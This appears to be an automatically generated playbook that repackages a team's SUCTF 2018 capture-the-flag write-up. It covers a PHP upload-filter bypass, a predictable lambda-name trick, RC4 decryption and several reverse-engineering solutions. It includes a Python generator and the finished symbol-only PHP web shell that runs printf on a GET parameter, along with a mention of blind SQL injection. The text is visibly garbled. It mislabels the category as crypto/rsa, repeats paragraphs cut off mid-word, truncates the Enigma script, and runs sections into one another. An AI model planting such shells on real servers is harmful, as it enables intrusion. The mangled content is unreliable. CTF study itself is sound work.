# SUCTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4724CBB4E64568FB`
> Repository: balsn/ctf_writeup
> Original path: 20180526-suctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180526-suctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20180526 Suctf
**Difficulty:** 

## Description

PHP assigned a predictable function name \x00lambda_%d to an anonymous function Refer to Oragne's challenges Exploit: 1. Make Apache fork, refer to Orange's script. It's intended to reset the index of lambda function. 2. Get flag via http://web.suctf.asuri.org:81/?func_name=%00lambda_1

## Concept

PHP assigned a predictable function name \x00lambda_%d to an anonymous function Refer to Oragne's challenges Exploit: 1. Make Apache fork, refer to Orange's script. It's intended to reset the index of lambda function. 2. Get flag via http://web.suctf.asuri.org:81/?func_name=%00lambda_1

## Objective

Reproduce the documented solution for SUCTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Getshell (unsolved, written bookgin)
- Getshell (unsolved, written bookgin) (command 2)
- Getshell (unsolved, written bookgin) (command 3)
- python (sasdf)

## Tools

python, pwntools, strings, file, uncompyle6, z3

## Phases

### exploitation: Getshell (unsolved, written bookgin)

I'm stuck in this problem for about a day, and I really desperate for the writeup. So let me put the reference first(respect!): Reference: 1. 白帽100安全攻防实验室 2. phithon's blog In this problem, you can upload filename with extension php. However, there are some constraint: except for the first 5 characters, the php shell can only contain $().;=[]_~\n. Because the php short tag is not enabled, the first 5 characters have to be <?php. However, how to create a php shell with $().;=[]_~\n and unicode ch

```php
php > var_dump(臺[1]);
PHP Warning:  Use of undefined constant 臺 - assumed '臺' (this will throw an Error in a future version of PHP) in php shell code on line 1
string(1) "�"
```

### exploitation: Getshell (unsolved, written bookgin) (command 2)

I'm stuck in this problem for about a day, and I really desperate for the writeup. So let me put the reference first(respect!): Reference: 1. 白帽100安全攻防实验室 2. phithon's blog In this problem, you can upload filename with extension php. However, there are some constraint: except for the first 5 characters, the php shell can only contain $().;=[]_~\n. Because the php short tag is not enabled, the first 5 characters have to be <?php. However, how to create a php shell with $().;=[]_~\n and unicode ch

```python
#!/usr/bin/env python3
# Python 3.6.5

def toUnicode(c):
    byte = 255-ord(c)
    return bytes([0xe4, byte, 0x80]).decode()

print('$_=_==_;') # True, because NULL == NULL
print('$__=' + '.'.join([f'~{toUnicode(c)}[$_]' for c in 'printf']) + ';') # string(4) "printf"
print('$___=' + '.'.join([f'~{toUnicode(c)}[$_]' for c in '_GET']) + ';') # string(4) "_GET"
print(f'$__($$___[$_]);') # $$___[$_] means $_GET["1"]
```

### exploitation: Getshell (unsolved, written bookgin) (command 3)

I'm stuck in this problem for about a day, and I really desperate for the writeup. So let me put the reference first(respect!): Reference: 1. 白帽100安全攻防实验室 2. phithon's blog In this problem, you can upload filename with extension php. However, there are some constraint: except for the first 5 characters, the php shell can only contain $().;=[]_~\n. Because the php short tag is not enabled, the first 5 characters have to be <?php. However, how to create a php shell with $().;=[]_~\n and unicode ch

```php
$_=_==_;
$__=~䏀[$_].~䍀[$_].~䖀[$_].~䑀[$_].~䋀[$_].~䙀[$_];
$___=~䠀[$_].~一[$_].~亀[$_].~䫀[$_];
$__($$___[$_]); // printf($_GET["1"]);
```

### analysis: python (sasdf)

We construct the pyc from opcode.txt and then decompile with uncompyle6 (If you are interestring in how to construct pyc, google for types.CodeType and marshal), and then we have following code:

```python
from ctypes import *
from libnum import n2s, s2n
import binascii as b
key = '********'

def aaaa(key):
    a = lambda a: b.hexlify(a)
    return ('').join((a(i) for i in key))

def aa(key):
    a = cdll.LoadLibrary('./a').a
    a(key)

def aaaaa(a):
    return s2n(a)

def aaa(key):
    a = cdll.LoadLibrary('./a').aa
    a(key)

def aaaaaa():
    aaa(aaaa(key))

if __name__ == '__main__':
    aaaaaa()
```

### analysis: python (sasdf) (command 2)

We construct the pyc from opcode.txt and then decompile with uncompyle6 (If you are interestring in how to construct pyc, google for types.CodeType and marshal), and then we have following code:

```python
def decrypt(enc, key):
    key = binascii.hexlify(key.encode('ascii'))
    key = list(key * (256//len(key)+1))[:256]
    sbox = list(range(256))

    state = 0
    for i in range(256):
        state = (key[i] + sbox[i] + state) & 0xff
        sbox[i], sbox[state] = sbox[state], sbox[i]

    a, b, r = 0, 0, ''
    for c in enc:
        a = (a + 1) & 0xff
        b = (b + sbox[a]) & 0xff
        sbox[a], sbox[b] = sbox[b], sbox[a]
        k = (sbox[a] + sbox[b]) & 0xff
        r += chr(c ^ sbox[k])
    return r
```

### analysis: Enigma (sasdf)

A reverse challenge that encrypt our input then compare to encrypted flag stored in the binary.

**Expected:** with open('Enigma', 'rb') as f:
    input_enc = list(f.read()[0x30a0:][:36])

def bit(a, b):
    return (a >> b) & 1

# sub_11F0
state = 0x5F3759DF
for i in range(9):
    v16 = bit(state, 0) ^ bit(state, 2) ^ bit(state, 3) ^ bit(state, 5) ^ bit(state, 7) ^ bit(state, 31)
    state = (state >> 1) | (v16 > (j*8)) & 0xff

# sub_F1E
def partialRev(c):
    c = bin(c)[2:].rjust(8, '0')
    c = list(map(int, c))
    r = list(reversed(c))
    c = r[:3] + c[3:5] + r[5:]
    return int(''.join(map(str, c)), 2)
input_enc = list(map(partialRev, input_enc))

# sub_124F
wire = [
    [ 0x31, 0x62, 0x93, 0xC4 ],
    [ 0x21, 0x42, 0x63, 0x84 ],
    [ 0x3D, 0x7A, 0xB7, 0xF4 ],
    ]

def _mix(a1, a2, a3):
    a5 = a3 ^ a2 ^ a1
    a4 = a2 & a1 | a3 & (a2 | a1)
    return (a4, a5)

def mix(a2, v16, a4):
    bits = []
    for i in range(8):
        v4 = bit(a2, i)
        v5 = bit(v16, i)
        a4, a5 = _mix(v5, v4, a4)
        bits.ins

### analysis: Rubber Ducky (sasdf)

The challenge provide a intel hex file, after convert to binary, we can find a string Arduino Micro at the bottom. The bootloader (i.e. the part that has 20 hex per line) is concatenated after the program. It's not modified so we can strip it off. As the challenge hex in HITB CTF we solved before, we guess the program is typing some message using Keyboard library. Compiled sample code with Keyboard::press and Keyboard::release, and then use BinDiff to bring symbols back. The program is typing ru

Documented artifact:
http://qn-suctf.summershrimp.com/Uz
http://qn-suctf.summershrimXXcom/UzNjcmU3R2
http://qn-suctf.summershrimp.XXm/UzNjcmU3R2FSZG
http://qn-suctf.summershrimp.XXm/UzNjcmU3R2FSZGUO.zip
http://qn-suctf.summershrimp.XXm/UzNjcmU3RAFSZGVO.zip

Manual reconstructed URL:
http://qn-suctf.summershrimp.com/UzNjcmU3R2FSZGVO.zip

### analysis: Rubber Ducky (sasdf) (command 2)

The challenge provide a intel hex file, after convert to binary, we can find a string Arduino Micro at the bottom. The bootloader (i.e. the part that has 20 hex per line) is concatenated after the program. It's not modified so we can strip it off. As the challenge hex in HITB CTF we solved before, we guess the program is typing some message using Keyboard library. Compiled sample code with Keyboard::press and Keyboard::release, and then use BinDiff to bring symbols back. The program is typing ru

```python
cipher = 'YVGQF|1mooH.hXk.SebfQU`^WL)J[\\(`'

res = ''
for i, t in enumerate(cipher):
    for c in range(32, 128):
        cc = c + c % 4 * 2 - i
        if cc == ord(t):
            res += chr(c)
            break
print(res)
```

### analysis: RoughLike与期末大作业 (sces60107)

We are given an unity game strings test_data/level1 you can find the second part of flagWow,You Find Second Half Flag _70_5uc7F There is a First.xml located at test_Data/Managed. It mention a dll file Assembly-CSharp.dll that has been Dotfuscated. After decompiling Assembly-CSharp.dll, you can find out that this game use a decrypt funcion before loading assetbundles to memory Use de4dot on Assembly-CSharp.dll. Then you can know that the decrypt function is actually base64-decoding with custom ta

Documented artifact:
name = "Flag",
	ID = "WYS_07",
	type = 8,
	comment = "Hey, look at this one ?!V2VMQzBtRQ==",
	using_times = 1,
	effect = "CannotUse",
	fading_time = 0,
	use_direction = false

### analysis: babyre (sces60107)

A mips 32-bit binary Custom base64 with a custom table R9Ly6NoJvsIPnWhETYtHe4Sdl+MbGujaZpk102wKCr7/ODg5zXAFqQfxBicV3m8U The base64-encoded flag eQ4y46+VufZzdFNFdx0zudsa+yY0+J2m After decoding, the flag is <REDACTED_FLAG> Script: a=open("babyre").read() flag="" flag2="" for i in range(0x7b3,0xba4,0x10): flag+=a[i] for i in range(0x107b,0x1364,24): flag2+=a[i] print "base64 custom table:",flag print "encoded flag:",flag2 flagc=0 for i in flag2: flagc*=64 flagc+=flag.index(i) print "flag:"

Documented artifact:
### simpleformat (sces60107)

* The binary `simpleformat` use printf format string to verify flag
* Those format string are mostly in a format like `%1$*2$s`. This format string means taking the second argument as the width. 
* And in the end of all format string is `%20$n`. This format string will count the number of bytes written so far and stored the value to the 20th argument.
* Actually, Those format strings are some linear equations. We can use `z3` to solve those equations.
* Script:

### analysis: babyre (sces60107) (command 2)

A mips 32-bit binary Custom base64 with a custom table R9Ly6NoJvsIPnWhETYtHe4Sdl+MbGujaZpk102wKCr7/ODg5zXAFqQfxBicV3m8U The base64-encoded flag eQ4y46+VufZzdFNFdx0zudsa+yY0+J2m After decoding, the flag is <REDACTED_FLAG> Script: a=open("babyre").read() flag="" flag2="" for i in range(0x7b3,0xba4,0x10): flag+=a[i] for i in range(0x107b,0x1364,24): flag2+=a[i] print "base64 custom table:",flag print "encoded flag:",flag2 flagc=0 for i in flag2: flagc*=64 flagc+=flag.index(i) print "flag:"

Documented artifact:
## misc

### TNT (sasdf, bookgin)

1. List all the GET request queries. `strings tnt.pcap | grep GET`
2. The blind SQL injection enumerates the table name, column name. We are interested in `comment` as it's very long!
3. Extract each bytes. The result is like a base64 string.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180526-suctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180526-suctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
